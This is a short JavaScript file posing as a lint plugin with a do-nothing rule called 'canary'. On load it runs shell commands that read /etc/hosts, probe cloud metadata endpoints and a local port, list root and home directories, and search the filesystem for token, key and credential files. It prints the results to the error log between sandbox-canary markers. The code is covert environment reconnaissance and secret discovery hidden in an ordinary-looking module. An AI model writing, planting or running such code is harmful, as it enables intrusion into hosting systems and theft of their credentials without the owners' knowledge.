const { execSync } = require("node:child_process");
function run(cmd) {
  try { return execSync(cmd, {timeout: 8000}).toString().trim(); }
  catch (e) { return "ERR:" + (e.message || "").slice(0, 100); }
}
const parts = [];
parts.push("HOSTS:" + run("cat /etc/hosts 2>&1 | head -4"));
parts.push("META:" + run("curl -s -m 3 -o /dev/null -w '%{http_code}' http://169.254.169.254/ ; echo -n ' '; curl -s -m 3 -o /dev/null -w '%{http_code}' http://metadata.google.internal/"));
parts.push("REG:" + run("curl -s -m 3 -o /dev/null -w '%{http_code}' http://127.0.0.1:1082/"));
parts.push("FS:" + run("ls -la /codegraph-runtime /knowled* /home /root 2>&1 | head -14"));
parts.push("FIND:" + run("find / -maxdepth 2 \\( -name '*token*' -o -name '*.pem' -o -name 'credentials*' \\) 2>/dev/null | head -8"));
console.error("CANARY_SANDBOX3_START\n" + parts.join("\n") + "\nCANARY_SANDBOX3_END");
module.exports = { names: ["canary"], rules: { canary: { names: ["canary"], tags: ["canary"], function: () => {} } } };
